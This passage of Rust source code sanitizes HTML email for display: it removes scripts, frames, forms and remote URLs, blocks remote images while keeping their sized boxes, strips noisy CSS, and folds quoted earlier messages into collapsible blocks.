//! HTML for the Web tab: sanitized before it ever reaches a rendering engine (defence in depth; the engine is also locked down).
//! Allowed: ordinary formatting, tables, links, inline styles without network references, embedded images as data: URIs.
//! Never allowed: scripts, frames, plugins, forms, event handlers, base/meta/link, remote or javascript: URLs of any kind.
//! A remote image is never fetched. When the sender sized it, the tag keeps that box (a transparent gif plus the declared ratio)
//! so the rest of the message stays where the sender put it. A width with `height:auto` (the usual newsletter slice) keeps a thin
//! strip of that width that shrinks with its cell (the height is unknown, so none is guessed). The address itself is not in the page.
use crate::html_text::{decode_entities, parse_tag_pub};

/// How much of the sender's styling the page keeps. Neither look relaxes any safety rule: Clean only removes more.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Default)]
pub enum Look {
    /// One font, one size, one line height, fixed paragraph spacing; spacer paragraphs and runs of `<br>` collapsed.
    #[default]
    Clean,
    /// The sender's own fonts, sizes and spacing (still sanitized).
    Original,
}

/// CSS properties that make mail look different from one message to the next.
fn is_visual_noise(prop: &str) -> bool {
    matches!(prop, "font-size" | "font-family" | "font" | "line-height" | "letter-spacing" | "word-spacing" | "text-indent") || prop.starts_with("margin")
}

/// The auto sides of a margin declaration, as `margin-left:auto;margin-right:auto` (whichever are auto), or "" when none is.
/// `margin:0 auto` and `margin-left:auto` centre or push a block; their other sides are sizes and stay stripped.
fn auto_sides(name: &str, value: &str) -> String {
    let v = value.trim().trim_end_matches("!important").trim().to_ascii_lowercase();
    let t: Vec<&str> = v.split_whitespace().collect();
    let (mut left, mut right) = (false, false);
    match name {
        "margin" => match t.len() {
            1 => { left = t[0] == "auto"; right = left; }
            2 | 3 => { left = t[1] == "auto"; right = left; }
            4 => { right = t[1] == "auto"; left = t[3] == "auto"; }
            _ => {}
        },
        "margin-left" => left = t.first() == Some(&"auto"),
        "margin-right" => right = t.first() == Some(&"auto"),
        _ => {}
    }
    match (left, right) { (true, true) => "margin-left:auto;margin-right:auto".into(), (true, false) => "margin-left:auto".into(), (false, true) => "margin-right:auto".into(), _ => String::new() }
}

/// Remove declarations of noisy properties from a style attribute or a style sheet. Everything else is kept byte for byte.
pub fn strip_visual_noise(css: &str) -> String { strip_noise(css, false) }

/// `keep_margins`: a table's margin is the sender's spacing around a block (a button's `margin:8px 0 24px`), not text spacing, so it stays.
fn strip_noise(css: &str, keep_margins: bool) -> String {
    let mut out = String::with_capacity(css.len());
    let (mut start, mut depth, mut quote) = (0usize, 0i32, None::<char>);
    let flush = |out: &mut String, seg: &str, delim: Option<char>| {
        let name = seg.split(':').next().unwrap_or("").trim().to_ascii_lowercase();
        if seg.contains(':') && is_visual_noise(&name) && !(keep_margins && name.starts_with("margin")) {
            // `margin: 0 auto` is how a sender centres a block; only the sizes are noise, the auto sides are layout
            let kept = if name.starts_with("margin") { auto_sides(&name, seg.split_once(':').map(|x| x.1).unwrap_or("")) } else { String::new() };
            out.push_str(&kept);
            if !kept.is_empty() && delim.is_some_and(|d| d == ';') { out.push(';'); }
            if delim == Some('}') { out.push('}'); }
            return;
        }
        out.push_str(seg);
        if let Some(d) = delim { out.push(d); }
    };
    for (i, ch) in css.char_indices() {
        match quote {
            Some(q) => { if ch == q { quote = None; } continue; }
            None => {}
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '(' => depth += 1,
            ')' => depth = (depth - 1).max(0),
            '{' if depth == 0 => { out.push_str(&css[start..=i]); start = i + 1; }
            ';' | '}' if depth == 0 => { flush(&mut out, &css[start..i], Some(ch)); start = i + 1; }
            _ => {}
        }
    }
    if start < css.len() { flush(&mut out, &css[start..], None); }
    out
}

fn is_blank_char(c: char) -> bool { c.is_whitespace() }

/// Skip whitespace, `&nbsp;` and `<br>` starting at byte `j`; returns where the run ends and how many `<br>` it held.
fn skip_blank_run(t: &str, mut j: usize) -> (usize, usize) {
    let mut brs = 0;
    loop {
        let rest = &t[j..];
        if let Some(c) = rest.chars().next().filter(|c| is_blank_char(*c)) { j += c.len_utf8(); continue; }
        if rest.starts_with("&nbsp;") { j += 6; continue; }
        if rest.starts_with("&#160;") { j += 6; continue; }
        if rest.starts_with("&#xa0;") { j += 6; continue; }
        if rest.starts_with("<br") && matches!(rest.as_bytes().get(3), Some(b'>' | b' ' | b'/')) {
            if let Some(e) = rest.find('>') { j += e + 1; brs += 1; continue; }
        }
        return (j, brs);
    }
}

/// Clean-look structure: drop empty `<p>`/`<div>` spacers, and squeeze 3+ `<br>` in a row to two. Only blank things are touched,
/// never text. Works on our own already-sanitized output (lower-case tags, `>` only ends tags).
pub fn tidy_structure(t: &str) -> String {
    let mut out = String::with_capacity(t.len());
    let mut i = 0;
    'scan: while i < t.len() {
        let rest = &t[i..];
        if rest.starts_with('<') {
            for tag in ["p", "div"] {
                let open = rest.strip_prefix('<').and_then(|r| r.strip_prefix(tag));
                if open.is_some_and(|r| matches!(r.as_bytes().first(), Some(b'>' | b' '))) {
                    if let Some(gt) = rest.find('>') {
                        let head = &rest[..=gt];
                        // spacers that carry a rule, colour or border are decoration, not spacing: keep them
                        if !head.contains("background") && !head.contains("border") && !head.contains("bgcolor") {
                            let (j, _) = skip_blank_run(t, i + gt + 1);
                            let close = format!("</{tag}>");
                            if t[j..].starts_with(&close) { i = j + close.len(); out.push('\n'); continue 'scan; }
                        }
                    }
                }
            }
            if rest.starts_with("<br") && matches!(rest.as_bytes().get(3), Some(b'>' | b' ' | b'/')) {
                let first = rest.find('>').map(|e| e + 1).unwrap_or(3);
                let (j, more) = skip_blank_run(t, i + first);
                if more >= 2 { out.push_str("<br><br>"); i = j; continue; }
            }
        }
        let c = rest.chars().next().unwrap();
        out.push(c);
        i += c.len_utf8();
    }
    out
}

// ---------------------------------------------------------------- earlier messages as folded blocks

/// One tag of our own (already sanitized) output: byte range, lower-case name, closing?, self-closing/void?
struct Tok<'a> { at: usize, end: usize, name: &'a str, closing: bool, leaf: bool }

fn toks(t: &str) -> Vec<Tok<'_>> {
    let mut v = Vec::new();
    let mut i = 0;
    while let Some(p) = t[i..].find('<') {
        let at = i + p;
        let Some(g) = t[at..].find('>') else { break };
        let end = at + g + 1;
        let inner = &t[at + 1..end - 1];
        let closing = inner.starts_with('/');
        let name_src = inner.trim_start_matches('/');
        let nlen = name_src.find(|c: char| !(c.is_ascii_alphanumeric() || c == '-')).unwrap_or(name_src.len());
        let name = &name_src[..nlen];
        if name == "style" && !closing { // never look inside a style sheet
            let close = t[end..].find("</style>").map(|e| end + e + 8).unwrap_or(t.len());
            v.push(Tok { at, end: close, name: "style", closing: false, leaf: true });
            i = close;
            continue;
        }
        let leaf = inner.ends_with('/') || matches!(name, "br" | "hr" | "img" | "input" | "col" | "meta" | "link" | "wbr")
            || matches!(name, "p" | "li" | "dt" | "dd" | "option"); // end tags of these are optional: never count them
        v.push(Tok { at, end, name, closing, leaf });
        i = end;
    }
    v
}

/// Where the element opened at `start` ends (after its closing tag), or None when it never closes.
fn element_end(ts: &[Tok], start: usize) -> Option<usize> {
    let mut depth = 0i32;
    for t in &ts[ts.partition_point(|t| t.at < start)..] {
        if t.leaf { continue; }
        if t.closing { depth -= 1; if depth == 0 { return Some(t.end); } if depth < 0 { return None; } } else { depth += 1; }
    }
    None
}

/// The nearest open element that encloses `start` (its tag start and end), when it is a `<div>`.
fn parent_div(ts: &[Tok], start: usize) -> Option<(usize, usize)> {
    let mut depth = 0i32;
    for t in ts[..ts.partition_point(|t| t.at < start)].iter().rev() {
        if t.leaf { continue; }
        if t.closing { depth += 1; } else if depth == 0 { return (t.name == "div").then_some((t.at, t.end)); } else { depth -= 1; }
    }
    None
}

/// End of the region that starts at `start` and runs over its following siblings: up to the next marker at the same level,
/// or up to the end of the parent, or the end of the page.
fn sibling_end(ts: &[Tok], start: usize, markers: &[usize], total: usize) -> usize {
    let mut depth = 0i32;
    for t in &ts[ts.partition_point(|t| t.at < start)..] {
        if t.at > start && depth == 0 && !t.closing && markers.binary_search(&t.at).is_ok() { return t.at; }
        if t.leaf { continue; }
        if t.closing { depth -= 1; if depth < 0 { return t.at; } } else { depth += 1; }
    }
    total
}

fn esc(s: &str) -> String { s.replace('&', "&amp;").replace('<', "&lt;").replace('>', "&gt;").replace('"', "&quot;") }

const FOLD_MIN_BEFORE: usize = 20;
const FOLD_MAX_AFTER: usize = 120;

/// Earlier messages of a reply or forward become closed `<details>` blocks (native, needs no script). Conservative: only
/// recognised mail-client markers count, the message must have its own text before them and almost nothing after, and
/// nothing is ever removed: opening a block shows exactly the sender's HTML. Returns the new page body and the block count.
pub fn fold_history(out: &str) -> (String, usize) {
    let lo = out.to_ascii_lowercase();
    const NEEDLES: [&str; 8] = ["divrplyfwdmsg", "border-top:solid #e1e1e1", "border-top:solid #b5c4df", "moz-cite-prefix", "gmail_quote", "<blockquote", "-----original message-----", "-----original message"];
    if !NEEDLES.iter().any(|n| lo.contains(n)) { return (out.to_string(), 0); } // the common case: nothing to look at
    let ts = toks(out);
    // (tag start, wraps only its own element?)
    let mut marks: Vec<(usize, bool)> = Vec::new();
    let mut add = |needle: &str, element: bool, names: &[&str]| {
        let mut from = 0;
        while let Some(p) = lo[from..].find(needle) {
            let pos = from + p; from = pos + needle.len();
            let at = if needle.starts_with('<') { pos } else { match lo[..pos].rfind('<') { Some(a) => a, None => continue } };
            if lo[at..pos].contains('>') { continue; } // inside text, not a tag
            let name = ts.get(ts.partition_point(|t| t.at < at)).filter(|t| t.at == at).map(|t| t.name).unwrap_or("");
            if !names.is_empty() && !names.contains(&name) { continue; }
            marks.push((at, element));
        }
    };
    add("id=\"divrplyfwdmsg\"", false, &["div"]);
    add("border-top:solid #e1e1e1", false, &["div", "p"]);
    add("border-top:solid #b5c4df", false, &["div", "p"]);
    add("class=\"moz-cite-prefix\"", false, &["div", "p"]);
    add("gmail_quote", true, &["div", "blockquote"]);
    add("<blockquote", true, &[]);
    // "-----Original Message-----" typed as the first words of a paragraph (plain-text style Outlook mail)
    {
        let needle = "-----original message-----";
        let mut from = 0;
        while let Some(p) = lo[from..].find(needle) {
            let pos = from + p; from = pos + needle.len();
            let k = ts.partition_point(|t| t.end <= pos);
            let Some(t) = ts[..k].iter().rev().find(|t| !t.closing) else { continue };
            if matches!(t.name, "p" | "div") && out[t.end..pos].replace("&nbsp;", "").trim().is_empty() { marks.push((t.at, false)); }
        }
    }
    marks.sort(); marks.dedup_by_key(|m| m.0);
    // Outlook web puts a rule right above its header block: it belongs to the earlier message
    for m in marks.iter_mut() {
        if m.1 { continue; }
        let before = out[..m.0].trim_end();
        if before.ends_with('>') {
            if let Some(h) = before.rfind('<') { if ts.get(ts.partition_point(|t| t.at < h)).is_some_and(|t| t.at == h && t.name == "hr" && !t.closing) { m.0 = h; } }
        }
    }
    // Outlook desktop wraps its header block in one more <div>: when the marker is that wrapper's first child, the wrapper is the unit
    for m in marks.iter_mut() {
        if m.1 { continue; }
        for _ in 0..3 {
            let Some((po, pe)) = parent_div(&ts, m.0) else { break };
            if out[pe..m.0].replace("&nbsp;", "").trim().is_empty() { m.0 = po; } else { break; }
        }
    }
    marks.sort(); marks.dedup_by_key(|m| m.0);
    // a region of following siblings ends at the next header-style marker, not at a quote that belongs to the same reply
    let starts: Vec<usize> = marks.iter().filter(|m| !m.1).map(|m| m.0).collect();

    let mut regions: Vec<(usize, usize)> = Vec::new();
    for &(at, element) in &marks {
        if regions.last().is_some_and(|r| at < r.1) { continue; } // inside a block we already have
        let end = if element { element_end(&ts, at) } else { Some(sibling_end(&ts, at, &starts, out.len())) };
        let Some(end) = end else { continue };
        if end > at { regions.push((at, end)); }
    }
    if regions.is_empty() { return (out.to_string(), 0); }
    let text_len = |h: &str| crate::html_text::html_to_text(h).trim().chars().count();
    if text_len(&out[..regions[0].0]) < FOLD_MIN_BEFORE { regions.remove(0); }
    if regions.is_empty() || text_len(&out[regions.last().unwrap().1..]) > FOLD_MAX_AFTER { return (out.to_string(), 0); }

    let mut page = String::with_capacity(out.len() + regions.len() * 64);
    let mut last = 0;
    for &(a, b) in &regions {
        page.push_str(&out[last..a]);
        let label = crate::quotes::describe(&crate::html_text::html_to_text(&out[a..b])).unwrap_or_else(|| "Earlier message".to_string());
        page.push_str("<details><summary>");
        page.push_str(&esc(&label));
        page.push_str("</summary>");
        page.push_str(&out[a..b]);
        page.push_str("</details>");
        last = b;
    }
    page.push_str(&out[last..]);
    (page, regions.len())
}

const PAGE_CSS_ORIGINAL: &str = "html{background:#fff;color:#000;color-scheme:only light}body{font:13px -apple-system,sans-serif;margin:12px;word-wrap:break-word}img{max-width:100%;height:auto}img[width]:not([data-keep-height]),img[style*='width']:not([data-keep-height]){height:auto!important}img[data-blocked]{background:#f2f2f2;color:#555;font:12px -apple-system,sans-serif;vertical-align:top}img[data-spacer]{background:transparent}details{border-left:3px solid #c8c8c8;margin:.8em 0;padding-left:10px}summary{cursor:pointer;color:#555;font:12px -apple-system,sans-serif}";
const PAGE_CSS_CLEAN: &str = "html{background:#fff;color:#000;color-scheme:only light}body{font:14px/1.5 -apple-system,'Helvetica Neue',sans-serif;margin:12px;word-wrap:break-word;container-type:inline-size}\
p,ul,ol,dl,blockquote,pre{margin:0 0 .7em}h1,h2,h3,h4,h5,h6{line-height:1.3;margin:.8em 0 .4em}h1{font-size:1.5em}h2{font-size:1.3em}h3{font-size:1.15em}h4,h5,h6{font-size:1em}\
pre,code,tt,kbd,samp{font:12.5px/1.45 ui-monospace,Menlo,monospace}table,td,th,div{max-width:100%;min-width:0!important}td,th{vertical-align:top;white-space:normal!important;overflow-wrap:anywhere}td:not([width]):not([style*='width']),th:not([width]):not([style*='width']){width:auto!important}img{max-width:100%!important;height:auto}img[width]:not([data-keep-height]),img[style*='width']:not([data-keep-height]){height:auto!important}img[data-blocked]{background:#f2f2f2;color:#555;font:12px -apple-system,sans-serif;vertical-align:top}img[data-spacer]{background:transparent}details{border-left:3px solid #c8c8c8;margin:.8em 0;padding-left:10px}summary{cursor:pointer;color:#555;font:12px -apple-system,sans-serif}";

/// Elements removed together with everything inside them.
const DROP_WITH_CONTENT: &[&str] = &["script", "iframe", "frame", "frameset", "object", "embed", "applet", "noscript", "template", "svg", "math",
                                     "form", "textarea", "select", "button", "input", "audio", "video", "canvas", "dialog", "portal", "head", "title"];
/// The only elements that are ever written to the page. Anything else loses its tag and keeps its text.
const ALLOWED_TAGS: &[&str] = &["a", "abbr", "address", "article", "aside", "b", "big", "blockquote", "br", "caption", "center", "cite", "code", "col", "colgroup",
    "dd", "del", "dfn", "div", "dl", "dt", "em", "figcaption", "figure", "font", "footer", "h1", "h2", "h3", "h4", "h5", "h6", "header", "hr", "i", "img", "ins",
    "kbd", "li", "main", "mark", "nav", "ol", "p", "pre", "q", "s", "samp", "section", "small", "span", "strike", "strong", "sub", "sup", "table", "tbody", "td",
    "tfoot", "th", "thead", "tr", "tt", "u", "ul", "var", "wbr"];

/// Attributes that can name a resource or run code: always removed.
const BAD_ATTRS: &[&str] = &["srcset", "background", "poster", "data", "action", "formaction", "ping", "codebase", "usemap", "longdesc", "manifest",
                             "xlink:href", "dynsrc", "lowsrc", "target", "rel", "ping", "autofocus", "contenteditable", "draggable", "is", "slot", "srcdoc"];

#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct WebStats {
    pub removed_elements: usize,
    pub removed_attributes: usize,
    pub embedded_images: usize,
    pub blocked_images: usize,
    /// Earlier messages folded into closed `<details>` blocks.
    pub folded_blocks: usize,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WebDoc {
    pub html: String,
    pub stats: WebStats,
}

pub const CSP: &str = "default-src 'none'; img-src data:; style-src 'unsafe-inline'; font-src 'none'; media-src 'none'; connect-src 'none'; frame-src 'none'; object-src 'none'; base-uri 'none'; form-action 'none'";

fn parse_attrs(s: &str) -> Vec<(String, Option<String>)> {
    let b = s.as_bytes();
    let mut i = 0;
    let mut out = vec![];
    while i < b.len() {
        while i < b.len() && (b[i].is_ascii_whitespace() || b[i] == b'/') { i += 1; }
        let start = i;
        while i < b.len() && !b[i].is_ascii_whitespace() && b[i] != b'=' && b[i] != b'/' { i += 1; }
        if i == start { i += 1; continue; }
        let name = s[start..i].to_ascii_lowercase();
        while i < b.len() && b[i].is_ascii_whitespace() { i += 1; }
        let mut val = None;
        if i < b.len() && b[i] == b'=' {
            i += 1;
            while i < b.len() && b[i].is_ascii_whitespace() { i += 1; }
            if i < b.len() && (b[i] == b'"' || b[i] == b'\'') {
                let q = b[i];
                let vs = i + 1;
                i = vs;
                while i < b.len() && b[i] != q { i += 1; }
                val = Some(s[vs..i.min(b.len())].to_string());
                i = (i + 1).min(b.len());
            } else {
                let vs = i;
                while i < b.len() && !b[i].is_ascii_whitespace() { i += 1; }
                val = Some(s[vs..i].to_string());
            }
        }
        out.push((name, val));
    }
    out
}

/// A URL-ish value after the tricks browsers undo: entities decoded, whitespace and control characters removed.
fn normalized_url(v: &str) -> String {
    decode_entities(v).chars().filter(|c| !c.is_control() && !c.is_whitespace() && *c != '\u{200B}' && *c != '\u{FEFF}').collect()
}

/// What a blocked remote picture in `background:` becomes: a flat gray image, so the box the sender sized (a photo grid cell, a hero
/// banner) shows the same gray block a blocked `<img>` does, and the sender's `no-repeat center / cover` still applies. Local, no request.
const BLOCKED_BACKGROUND: &str = "linear-gradient(#f2f2f2,#f2f2f2)";

/// Is the declaration being written a `background:` shorthand with no colour of its own? Then the picture was all it painted and the gray
/// stands in for it. With a colour (`url(x) #c2410c`) the sender's colour is the fallback and must show, so the picture is just dropped.
/// `before` is the output so far, `after` the input after the url.
fn bare_background_shorthand(before: &str, after: &str) -> bool {
    let start = before.rfind([';', '{']).map(|i| i + 1).unwrap_or(0);
    let head = &before[start..];
    let Some((name, value)) = head.split_once(':') else { return false };
    if !name.trim().eq_ignore_ascii_case("background") { return false; }
    let tail = &after[..after.find([';', '}']).unwrap_or(after.len())];
    let rest = format!("{value}{tail}").to_ascii_lowercase();
    !(rest.contains('#') || rest.contains("rgb") || rest.contains("hsl") || rest.contains("transparent"))
}

/// Remove network references and script hooks from CSS text.
pub fn clean_css(css: &str) -> String {
    let mut s = css.to_string();
    // comments can hide keywords from naive filters: drop them first
    while let Some(a) = s.find("/*") { let e = s[a..].find("*/").map(|e| a + e + 2).unwrap_or(s.len()); s.replace_range(a..e, ""); }
    let lower = s.to_ascii_lowercase();
    let mut out = String::with_capacity(s.len());
    let mut i = 0;
    while i < s.len() {
        let rest_l = &lower[i..];
        if rest_l.starts_with("@import") || rest_l.starts_with("@charset") || rest_l.starts_with("@font-face") || rest_l.starts_with("@namespace") {
            // drop the whole rule
            let end = if rest_l.starts_with("@font-face") { s[i..].find('}').map(|e| i + e + 1) } else { s[i..].find(';').map(|e| i + e + 1) }.unwrap_or(s.len());
            i = end;
            continue;
        }
        if rest_l.starts_with("url(") || rest_l.starts_with("image-set(") || rest_l.starts_with("expression(") || rest_l.starts_with("-moz-binding") || rest_l.starts_with("behavior") {
            if rest_l.starts_with("url(") {
                let end = s[i..].find(')').map(|e| i + e + 1).unwrap_or(s.len());
                let inner = normalized_url(&s[i + 4..end.saturating_sub(1).max(i + 4)]).trim_matches(['"', '\'']).to_ascii_lowercase();
                if inner.starts_with("data:image/") && !inner.contains("svg") { out.push_str(&s[i..end]); }
                else if bare_background_shorthand(&out, &s[end..]) { out.push_str(BLOCKED_BACKGROUND); }
                else { out.push_str("none"); }
                i = end;
                continue;
            }
            // other dangerous constructs: skip to the end of the declaration
            let end = s[i..].find([';', '}']).map(|e| i + e).unwrap_or(s.len());
            i = end;
            continue;
        }
        let ch = s[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// 1×1 transparent GIF. A blocked image uses it as `src` so the engine has a real (local) image to size;
/// the declared ratio, not this pixel, decides the box. Allowed by `img-src data:`.
/// The room a fixed width may use: the width of the page body (`body{container-type:inline-size}` in the Clean stylesheet), so it excludes the
/// scrollbar and the margins (`100vw` includes a classic scrollbar and overshot by about 15px). NOT a percentage: a percentage inside `min()` is unresolved while the
/// engine sizes a parent table, so the parent sizes itself to the text and not to the width the sender stated (measured on Instagram: 443px
/// became 508px). A container length is definite.
const FIT_ROOM: &str = "100cqw";

/// Height of the strip that stands in for a remote image whose height the sender left to the picture.
const STRIP_HEIGHT: u32 = 32;

const PLACEHOLDER_GIF: &str = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7";

#[derive(Clone, Copy)]
struct PxLen { px: f64, raw: f64, pt: bool }
enum Dim { Px(PxLen), Pct }
struct ImageBox { extra: String, keep_height: bool, spacer: bool }

fn fmt_px(n: f64) -> String {
    if (n - n.round()).abs() < 1e-3 && n.abs() < 1e7 { format!("{}", n.round() as i64) }
    else { format!("{n:.2}").trim_end_matches('0').trim_end_matches('.').to_string() }
}

/// A length we can turn into a box. Anything else (`em`, `calc`, `auto`) is the sender's own CSS and is left alone.
fn parse_dim(v: &str) -> Option<Dim> {
    let lower = v.trim().trim_matches(|c| c == '"' || c == '\'').to_ascii_lowercase();
    if lower.is_empty() { return None; }
    if let Some(n) = lower.strip_suffix('%') {
        let n: f64 = n.trim().parse().ok()?;
        return (n >= 0.0 && n.is_finite()).then_some(Dim::Pct);
    }
    let (num, pt) = if let Some(n) = lower.strip_suffix("px") { (n.trim(), false) }
        else if let Some(n) = lower.strip_suffix("pt") { (n.trim(), true) }
        else if lower.bytes().all(|c| c.is_ascii_digit() || c == b'.' || c == b'-') { (lower.as_str(), false) }
        else { return None };
    let n: f64 = num.parse().ok()?;
    if n <= 0.0 || !n.is_finite() || n > 8192.0 { return None; }
    let px = if pt { n * 4.0 / 3.0 } else { n };
    (px <= 8192.0).then_some(Dim::Px(PxLen { px, raw: n, pt }))
}

fn style_decls(style: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    let (mut start, mut depth, mut quote) = (0usize, 0i32, None::<char>);
    for (i, ch) in style.char_indices() {
        if let Some(q) = quote { if ch == q { quote = None; } continue; }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '(' => depth += 1,
            ')' => depth = (depth - 1).max(0),
            ';' if depth == 0 => { push_style_decl(&mut out, &style[start..i]); start = i + 1; }
            _ => {}
        }
    }
    push_style_decl(&mut out, &style[start..]);
    out
}

fn push_style_decl(out: &mut Vec<(String, String)>, seg: &str) {
    let Some((n, v)) = seg.split_once(':') else { return };
    let name = n.trim().to_ascii_lowercase();
    let val = v.trim().trim_end_matches("!important").trim();
    if name.is_empty() || val.is_empty() { return; }
    if let Some(prev) = out.iter_mut().find(|(k, _)| k == &name) { prev.1 = val.to_string(); } else { out.push((name, val.to_string())); }
}

/// The data URI to write for an image that is allowed (embedded or a safe `data:` image), or None when it must not load.
fn resolved_image_src(raw: &str, cid: &dyn Fn(&str) -> Option<String>) -> Option<String> {
    let u = normalized_url(raw);
    if let Some(id) = u.strip_prefix("cid:").or_else(|| u.strip_prefix("CID:")) { return cid(id); }
    let l = u.to_ascii_lowercase();
    (l.starts_with("data:image/") && !l.starts_with("data:image/svg")).then(|| u)
}

/// How to keep a blocked image's box. None when the image is allowed, or the sender gave no size we can honour.
/// A width and a height in px/pt become `aspect-ratio` (the page then scales the box like a real image).
/// A height without a px width (a `100%` bar) is kept as an explicit height, and opts out of `height:auto!important`.
fn blocked_image_box(attrs: &str, cid: &dyn Fn(&str) -> Option<String>, clean: bool) -> Option<ImageBox> {
    let parsed = parse_attrs(attrs);
    let src = parsed.iter().find(|(n, _)| n == "src").and_then(|(_, v)| v.as_deref())?;
    if resolved_image_src(src, cid).is_some() { return None; }
    let style_raw = parsed.iter().find(|(n, _)| n == "style").and_then(|(_, v)| v.as_deref()).unwrap_or("");
    let style = clean_css(&decode_entities(style_raw));
    let style = if clean { strip_visual_noise(&style) } else { style };
    let decls = style_decls(&style);
    let decl = |name: &str| decls.iter().rev().find(|(n, _)| n == name).map(|(_, v)| v.as_str());
    let attrv = |name: &str| parsed.iter().find(|(n, _)| n == name).and_then(|(_, v)| v.as_deref());
    let chosen = |style_val: Option<&str>, attr_val: Option<&str>| if let Some(s) = style_val { parse_dim(s) } else { attr_val.and_then(parse_dim) };
    let width = chosen(decl("width"), attrv("width"));
    let height = chosen(decl("height"), attrv("height"));
    if let Some(built) = match (&width, &height) {
        (Some(Dim::Px(w)), Some(Dim::Px(h))) => {
            let (a, b) = if w.pt == h.pt { (w.raw, h.raw) } else { (w.px, h.px) };
            Some(ImageBox { extra: format!("aspect-ratio:{}/{}", fmt_px(a), fmt_px(b)), keep_height: false, spacer: w.px.min(h.px) <= 2.0 })
        }
        (_, Some(Dim::Px(h))) => Some(ImageBox {
            extra: if decl("height").and_then(parse_dim).is_some() { String::new() } else { format!("height:{}px", fmt_px(h.px)) },
            keep_height: true,
            spacer: h.px <= 2.0,
        }),
        _ => None,
    } { return Some(built); }
    // A width and no height (`height:auto`, the usual newsletter slice): the height belongs to the picture and is not in the message.
    // `width:100%` in the style means "fill the cell", so the design width is the attribute (600, 150, 300) when there is one.
    // The stand-in is `width:Npx;max-width:100%`: a percentage max-width counts as zero in a cell's minimum, so cells still
    // shrink and a row of slices stays a row (no table rewriting), and it grows to N where the cell has room. The height is a
    // thin fixed strip: the real height is not in the message and no constant fits (measured on 95 real images: true height/width
    // 0.15 to 1.25), so the strip claims no proportions. Columns and widths are what this keeps.
    let design = match attrv("width").and_then(parse_dim) { Some(Dim::Px(w)) => Some(w), _ => match width { Some(Dim::Px(w)) => Some(w), _ => None } };
    let w = design.filter(|w| w.px > 3.0)?;
    Some(ImageBox { extra: format!("width:{}px;max-width:100%;height:{}px", fmt_px(w.px), STRIP_HEIGHT), keep_height: true, spacer: false })
}

/// Clean: a table the sender gave a fixed pixel width (attribute or style) keeps it where the window has room and shrinks to the window where
/// it has not: `width:min(Npx,100cqw)`. A table's `max-width` is not honoured by the engine, and forcing `width:auto` would shrink-wrap every table
/// (a centred column loses its room, an icon row packs together). A percentage or missing width is left as it is.
fn table_fit_width(attrs: &str) -> Option<String> {
    let parsed = parse_attrs(attrs);
    let attrv = |name: &str| parsed.iter().find(|(n, _)| n == name).and_then(|(_, v)| v.as_deref());
    let style = clean_css(&decode_entities(attrv("style").unwrap_or("")));
    let decls = style_decls(&style);
    let from_style = decls.iter().rev().find(|(n, _)| n == "width").map(|(_, v)| v.as_str());
    let dim = match from_style { Some(v) => parse_dim(v), None => attrv("width").and_then(parse_dim) };
    match dim { Some(Dim::Px(w)) => Some(format!("width:min({}px,{FIT_ROOM})!important", fmt_px(w.px))), _ => None }
}

fn with_box_style(css: &str, extra: &str) -> String {
    if extra.is_empty() { return css.to_string(); }
    let t = css.trim();
    if t.is_empty() { extra.to_string() } else if t.ends_with(';') { format!("{t}{extra}") } else { format!("{t};{extra}") }
}

fn push_attr(out: &mut String, name: &str, value: &str) {
    out.push(' ');
    out.push_str(name);
    out.push_str("=\"");
    out.push_str(&value.replace('&', "&amp;").replace('"', "&quot;").replace('<', "&lt;").replace('>', "&gt;"));
    out.push('"');
}

/// `cid` resolves "pic@x" to a complete `data:image/...;base64,...` URI (or None).
pub fn sanitize(html: &str, cid: &dyn Fn(&str) -> Option<String>) -> WebDoc { sanitize_look(html, cid, Look::Original) }

pub fn sanitize_look(html: &str, cid: &dyn Fn(&str) -> Option<String>, look: Look) -> WebDoc {
    let clean = look == Look::Clean;
    let mut out = String::with_capacity(html.len());
    let mut stats = WebStats::default();
    let mut i = 0;
    let mut skip: Option<(String, usize)> = None;
    while i < html.len() {
        let rest = &html[i..];
        if rest.starts_with("<!--") { i += rest.find("-->").map(|e| e + 3).unwrap_or(rest.len()); continue; }
        if rest.starts_with("<![CDATA[") { i += rest.find("]]>").map(|e| e + 3).unwrap_or(rest.len()); continue; }
        if rest.starts_with("<!") || rest.starts_with("<?") { i += rest.find('>').map(|e| e + 1).unwrap_or(rest.len()); continue; }
        if rest.starts_with('<') {
            if let Some((tag, used)) = parse_tag_pub(&rest[1..]) {
                i += 1 + used;
                let n = tag.name.as_str();
                if let Some((ref name, ref mut depth)) = skip {
                    if n == name && !tag.self_closing {
                        if tag.closing { if *depth == 0 { skip = None; } else { *depth -= 1; } } else { *depth += 1; }
                    }
                    continue;
                }
                if DROP_WITH_CONTENT.contains(&n) {
                    stats.removed_elements += 1;
                    if !tag.closing && !tag.self_closing {
                        if n == "script" || n == "textarea" || n == "title" {
                            // raw-text elements: jump straight to the closing tag, ignoring any "<" inside
                            let close = format!("</{n}");
                            let lower = html[i..].to_ascii_lowercase();
                            i += lower.find(&close).and_then(|e| html[i + e..].find('>').map(|g| e + g + 1)).unwrap_or(html.len() - i);
                        } else {
                            skip = Some((tag.name.clone(), 0));
                        }
                    }
                    continue;
                }
                if n != "style" && !ALLOWED_TAGS.contains(&n) { stats.removed_elements += 1; continue; } // allowlist: unknown tags vanish, their text stays
                if n == "style" {
                    if tag.closing { out.push_str("</style>"); continue; }
                    let lower = html[i..].to_ascii_lowercase();
                    let end = lower.find("</style").unwrap_or(html.len() - i);
                    out.push_str("<style>");
                    let css = clean_css(&html[i..i + end]);
                    out.push_str(&(if clean { strip_visual_noise(&css) } else { css }).replace("</", "<\\/"));
                    out.push_str("</style>");
                    i += end;
                    i += html[i..].find('>').map(|e| e + 1).unwrap_or(html.len() - i);
                    continue;
                }
                if tag.closing {
                    out.push_str("</");
                    out.push_str(n);
                    out.push('>');
                    continue;
                }
                // computed before the attributes are written: a blocked image's src is replaced, and its style gains the ratio
                let image_box = if n == "img" { blocked_image_box(tag.attrs, cid, clean) } else { None };
                let table_fit = if clean && n == "table" { table_fit_width(tag.attrs) } else { None };
                let mut wrote_style = false;
                out.push('<');
                out.push_str(n);
                for (name, value) in parse_attrs(tag.attrs) {
